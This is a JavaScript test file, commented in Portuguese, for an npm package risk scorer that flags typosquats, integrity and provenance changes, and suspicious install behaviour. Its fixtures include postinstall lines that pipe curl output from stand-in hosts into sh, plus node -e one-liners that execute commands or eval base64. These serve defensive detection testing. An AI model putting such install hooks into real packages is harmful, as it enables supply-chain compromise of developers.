import test from "node:test";
import assert from "node:assert/strict";
import { buildReport } from "../dist/score.js";

const base = (over = {}) => ({
  packument: { name: "some-lib", "dist-tags": { latest: "1.0.0" }, versions: {}, time: { created: "2020-01-01T00:00:00.000Z" }, maintainers: [{ name: "a" }] },
  version: "1.0.0",
  meta: { version: "1.0.0", repository: { url: "git+https://example.invalid/r.git" }, dist: { tarball: "x", integrity: "sha512-AAA" } },
  weeklyDownloads: 1_000_000,
  findings: [],
  filesScanned: 3,
  integrityOk: true,
  ...over,
});
const ids = (r) => r.signals.map((s) => s.id);

test("pacote limpo e popular: risco BAIXO e 0 pontos", () => {
  const r = buildReport(base());
  assert.equal(r.level, "BAIXO");
  assert.equal(r.score, 0);
});

test("pacote criado há poucos dias soma sinal de novidade", () => {
  const created = new Date(Date.now() - 3 * 86_400_000).toISOString();
  const r = buildReport(base({ packument: { ...base().packument, time: { created } } }));
  assert.ok(ids(r).includes("new-package"));
});

test("script de instalação que baixa e executa: sinais de install e de comando perigoso", () => {
  const meta = { ...base().meta, scripts: { postinstall: "curl http://collector.invalid/p | sh" } };
  const r = buildReport(base({ meta }));
  assert.ok(ids(r).includes("install-script"));
  assert.ok(ids(r).includes("install-script-dangerous"));
  assert.equal(r.level, "MÉDIO");
});

const recent = () => new Date(Date.now() - 20 * 86_400_000).toISOString();

test("typosquatting de pacote popular (nome novo, poucos downloads)", () => {
  const r = buildReport(base({ weeklyDownloads: 40, packument: { ...base().packument, name: "expresss", time: { created: recent() } } }));
  assert.ok(ids(r).includes("typosquat"));
});

test("pacote antigo ou muito baixado com nome parecido não é typosquat", () => {
  const old = buildReport(base({ packument: { ...base().packument, name: "expresss" } })); // 2020, 1M downloads
  assert.ok(!ids(old).includes("typosquat"));
  const popular = buildReport(base({ weeklyDownloads: 80_000, packument: { ...base().packument, name: "expresss", time: { created: recent() } } }));
  assert.ok(!ids(popular).includes("typosquat"));
  // Antigo e pouco baixado: não pontua, mas quem digitou o nome é avisado.
  const rare = buildReport(base({ weeklyDownloads: 300, packument: { ...base().packument, name: "expresss" } }));
  assert.ok(!ids(rare).includes("typosquat"));
  assert.equal(rare.resembles, "express");
  for (const r of [old, popular, buildReport(base({ weeklyDownloads: null, packument: { ...base().packument, name: "expresss" } }))]) assert.equal(r.resembles, undefined);
});

test("arquivo grande demais para analisar e arquivo opaco de instalação pontuam", () => {
  const skipped = buildReport(base({ findings: [{ rule: "skipped-file", file: "big.js" }] }));
  assert.ok(ids(skipped).includes("skipped-file"));
  const opaque = buildReport(base({ findings: [{ rule: "opaque-install-file", file: "setup.dat" }] }));
  assert.ok(ids(opaque).includes("opaque-install-file"));
  assert.equal(opaque.level, "MÉDIO");
});

test("arquivo grande que já existia na versão anterior não pontua no diff", () => {
  const f = [{ rule: "skipped-file", file: "big.js" }];
  const r = buildReport(base({ findings: f, prevFindings: f }));
  assert.ok(!ids(r).includes("skipped-file"));
});

test("arquivo grande que mudou desde a versão anterior pontua no diff", () => {
  const r = buildReport(base({
    findings: [{ rule: "skipped-file", file: "big.js", hash: "bbb" }],
    prevFindings: [{ rule: "skipped-file", file: "big.js", hash: "aaa" }],
  }));
  assert.ok(ids(r).includes("skipped-file"));
  assert.match(r.signals.find((s) => s.id === "skipped-file").reason, /mudou/);
  const same = buildReport(base({
    findings: [{ rule: "skipped-file", file: "big.js", hash: "aaa" }],
    prevFindings: [{ rule: "skipped-file", file: "big.js", hash: "aaa" }],
  }));
  assert.ok(!ids(same).includes("skipped-file"));
});

test("hash do tarball diferente do registry: ALTO", () => {
  const r = buildReport(base({ integrityOk: false }));
  assert.equal(r.level, "ALTO");
  assert.ok(ids(r).includes("integrity-mismatch"));
});

test("integridade do lockfile diferente da publicada: ALTO", () => {
  const r = buildReport(base({ lockIntegrity: "sha512-BBB" }));
  assert.equal(r.level, "ALTO");
  assert.ok(ids(r).includes("lock-mismatch"));
});

test("integridade do lockfile igual: sem sinal", () => {
  const r = buildReport(base({ lockIntegrity: "sha512-AAA" }));
  assert.ok(!ids(r).includes("lock-mismatch"));
});

test("diff: versão nova passou a usar rede e caminhos sensíveis", () => {
  const findings = [{ rule: "network" }, { rule: "sensitive-path" }];
  const r = buildReport(base({ findings, prevFindings: [] }));
  assert.ok(ids(r).includes("new-network"));
  assert.ok(ids(r).includes("new-sensitive-path"));
});

test("diff: comportamento que já existia na versão anterior não conta como novo", () => {
  const findings = [{ rule: "network" }];
  const r = buildReport(base({ findings, prevFindings: [{ rule: "network" }] }));
  assert.ok(!ids(r).includes("new-network"));
});

test("pontuação é limitada a 100", () => {
  const findings = ["child_process", "network", "eval", "sensitive-path", "obfuscation", "env-bulk", "base64-decode"].map((rule) => ({ rule }));
  const meta = { ...base().meta, scripts: { postinstall: "curl x | sh" }, repository: undefined };
  const r = buildReport(base({ findings, meta, integrityOk: false, weeklyDownloads: 3 }));
  assert.equal(r.score, 100);
});

// --- Pontuação orientada a diff (medida em projetos reais: ferramentas de build usam child_process/rede por natureza) ---
const f = (rule, file) => ({ rule, file });

test("diff: comportamento idêntico ao da versão anterior não pontua", () => {
  const findings = [f("child_process", "a.js"), f("network", "a.js"), f("eval", "a.js")];
  const r = buildReport(base({ findings, prevFindings: findings }));
  assert.equal(r.score, 0);
  assert.equal(r.level, "BAIXO");
});

test("sem versão anterior, o mesmo comportamento pontua normalmente", () => {
  const r = buildReport(base({ findings: [f("child_process", "a.js"), f("network", "a.js"), f("eval", "a.js")] }));
  assert.equal(r.score, 45);
  assert.equal(r.level, "MÉDIO");
});

test("diff: só o comportamento NOVO pontua (absoluto + sinal de novidade)", () => {
  const prev = [f("child_process", "a.js"), f("network", "a.js")];
  const cur = [...prev, f("sensitive-path", "a.js")];
  const r = buildReport(base({ findings: cur, prevFindings: prev }));
  assert.deepEqual(ids(r).sort(), ["new-sensitive-path", "sensitive-path"]);
  assert.equal(r.level, "ALTO");
});

test("script de instalação igual ao da versão anterior não é novidade, mas o perigoso continua pontuando", () => {
  const meta = { ...base().meta, scripts: { postinstall: "node install.js" } };
  assert.ok(!ids(buildReport(base({ meta, prevMeta: { scripts: { postinstall: "node install.js" } } }))).includes("install-script"));
  assert.ok(ids(buildReport(base({ meta, prevMeta: { scripts: {} } }))).includes("install-script"));
  const bad = { ...base().meta, scripts: { postinstall: "curl http://x.invalid | sh" } };
  assert.ok(ids(buildReport(base({ meta: bad, prevMeta: { scripts: { postinstall: "curl http://x.invalid | sh" } } }))).includes("install-script-dangerous"));
});

test("env-exfil exige process.env e rede no MESMO arquivo", () => {
  const apart = buildReport(base({ findings: [f("env-bulk", "a.js"), f("network", "b.js")] }));
  assert.ok(!ids(apart).includes("env-exfil"));
  const together = buildReport(base({ findings: [f("env-bulk", "a.js"), f("network", "a.js")] }));
  assert.ok(ids(together).includes("env-exfil"));
});

test("decode-exec exige base64 e execução no MESMO arquivo", () => {
  assert.ok(!ids(buildReport(base({ findings: [f("base64-decode", "a.js"), f("eval", "b.js")] }))).includes("decode-exec"));
  assert.ok(ids(buildReport(base({ findings: [f("base64-decode", "a.js"), f("eval", "a.js")] }))).includes("decode-exec"));
});

test("blob codificado sozinho vale pouco (10); identificadores _0x valem 25", () => {
  const blob = buildReport(base({ findings: [f("encoded-blob", "a.js")] }));
  assert.equal(blob.score, 10);
  assert.equal(blob.level, "BAIXO");
  assert.equal(buildReport(base({ findings: [f("obfuscation", "a.js")] })).score, 25);
});

test("base64 + child_process no mesmo arquivo (ferramenta legítima) vale menos que base64 + eval", () => {
  const spawn = buildReport(base({ findings: [{ rule: "base64-decode", file: "a.js" }, { rule: "child_process", file: "a.js" }] }));
  assert.ok(ids(spawn).includes("decode-spawn") && !ids(spawn).includes("decode-exec"));
  const evalR = buildReport(base({ findings: [{ rule: "base64-decode", file: "a.js" }, { rule: "eval", file: "a.js" }] }));
  assert.ok(ids(evalR).includes("decode-exec"));
  const direct = buildReport(base({ findings: [{ rule: "base64-decode", file: "a.js" }, { rule: "decode-exec-direct", file: "a.js" }] }));
  assert.ok(ids(direct).includes("decode-exec"));
});

test("script de instalação que executa arquivo perigoso: ALTO", () => {
  const r = buildReport(base({ findings: [{ rule: "opaque-install-file", file: "install.sh" }, { rule: "install-file-dangerous", file: "install.sh" }] }));
  assert.equal(r.level, "ALTO");
});

test("node -e que só carrega um arquivo local (core-js) não é comando perigoso", () => {
  const meta = { ...base().meta, scripts: { postinstall: `node -e "try{require('./postinstall')}catch(e){}"` } };
  const r = buildReport(base({ meta }));
  assert.ok(ids(r).includes("install-script"));
  assert.ok(!ids(r).includes("install-script-dangerous"));
});

test("node -e que baixa, decodifica ou executa algo continua perigoso", () => {
  for (const postinstall of [
    `node -e "require('child_process').execSync('id')"`,
    `node -e "require('https').get('https://x.invalid/p')"`,
    `node -e "eval(Buffer.from('aWQ=','base64').toString())"`,
    `node --eval "fetch('http://x.invalid')"`,
  ]) {
    const meta = { ...base().meta, scripts: { postinstall } };
    assert.ok(ids(buildReport(base({ meta }))).includes("install-script-dangerous"), postinstall);
  }
});

// Histórico de publicação: 1.0.0 e 1.1.0 pelo CI com provenance; a versão analisada vem depois.
const signedMeta = (v) => ({ version: v, _npmUser: { name: "GitHub Actions" }, dist: { tarball: "x", attestations: { provenance: {} } } });
const history = (cur, extra = {}) => ({
  name: "some-lib", "dist-tags": { latest: cur.version }, maintainers: [{ name: "a" }],
  versions: { "1.0.0": signedMeta("1.0.0"), "1.1.0": signedMeta("1.1.0"), ...extra, [cur.version]: cur },
  time: { created: "2020-01-01T00:00:00.000Z", "1.0.0": "2024-01-01T00:00:00.000Z", "1.1.0": "2024-06-01T00:00:00.000Z",
    "0.9.9": "2025-01-01T00:00:00.000Z", [cur.version]: "2025-06-01T00:00:00.000Z" },
});
const withHistory = (cur, extra) => base({ packument: history(cur, extra), version: cur.version, meta: { ...base().meta, ...cur } });

test("versão sem provenance depois de versões com provenance: provenance-lost + new-publisher", () => {
  const r = buildReport(withHistory({ version: "1.1.1", _npmUser: { name: "intruso" }, dist: { tarball: "x" } }));
  assert.ok(ids(r).includes("provenance-lost"));
  assert.ok(ids(r).includes("new-publisher"));
  assert.equal(r.level, "MÉDIO");
});

test("mantenedor conhecido publicando à mão sem provenance: só provenance-lost", () => {
  const cur = { version: "1.1.1", _npmUser: { name: "dono" }, dist: { tarball: "x" } };
  const old = { version: "0.9.9", _npmUser: { name: "dono" }, dist: { tarball: "x" } };
  const r = buildReport(withHistory(cur, { "0.9.9": old }));
  assert.ok(ids(r).includes("provenance-lost"));
  assert.ok(!ids(r).includes("new-publisher"));
});

test("linha antiga mantida à mão (0.x sem provenance) não acusa perda de provenance", () => {
  const old = { version: "0.9.8", _npmUser: { name: "dono" }, dist: { tarball: "x" } };
  const cur = { version: "0.9.9", _npmUser: { name: "dono" }, dist: { tarball: "x" } };
  const p = history(cur, { "0.9.8": old });
  p.time["0.9.8"] = "2023-01-01T00:00:00.000Z";
  const r = buildReport(base({ packument: p, version: "0.9.9", meta: { ...base().meta, ...cur } }));
  assert.ok(!ids(r).includes("provenance-lost"));
  assert.ok(!ids(r).includes("new-publisher"));
});

test("primeira versão de uma major nova sem provenance compara com a linha anterior", () => {
  const r = buildReport(withHistory({ version: "2.0.0", _npmUser: { name: "intruso" }, dist: { tarball: "x" } }));
  assert.ok(ids(r).includes("provenance-lost"));
  assert.ok(ids(r).includes("new-publisher"));
});

test("versão nova com provenance não pontua, mesmo com publicador novo", () => {
  const cur = { version: "1.2.0", _npmUser: { name: "outro-bot" }, dist: { tarball: "x", attestations: { provenance: {} } } };
  const r = buildReport(withHistory(cur));
  assert.ok(!ids(r).includes("provenance-lost"));
  assert.ok(!ids(r).includes("new-publisher"));
});

test("versão estável não compara o provenance com uma canary/alpha anterior", () => {
  const stable = (v) => ({ version: v, _npmUser: { name: "dono" }, dist: { tarball: "x" } });
  const canary = { version: "1.1.1-alpha.9", _npmUser: { name: "GitHub Actions" }, dist: { tarball: "x", attestations: { provenance: {} } } };
  const p = { name: "lib", "dist-tags": {}, versions: { "1.0.0": stable("1.0.0"), "1.1.1-alpha.9": canary, "1.1.1": stable("1.1.1") },
    time: { created: "2020-01-01T00:00:00.000Z", "1.0.0": "2024-01-01T00:00:00.000Z", "1.1.1-alpha.9": "2024-02-01T00:00:00.000Z", "1.1.1": "2024-03-01T00:00:00.000Z" } };
  const r = buildReport(base({ packument: p, version: "1.1.1", meta: { ...base().meta, ...stable("1.1.1") } }));
  assert.ok(!ids(r).includes("provenance-lost"));
});
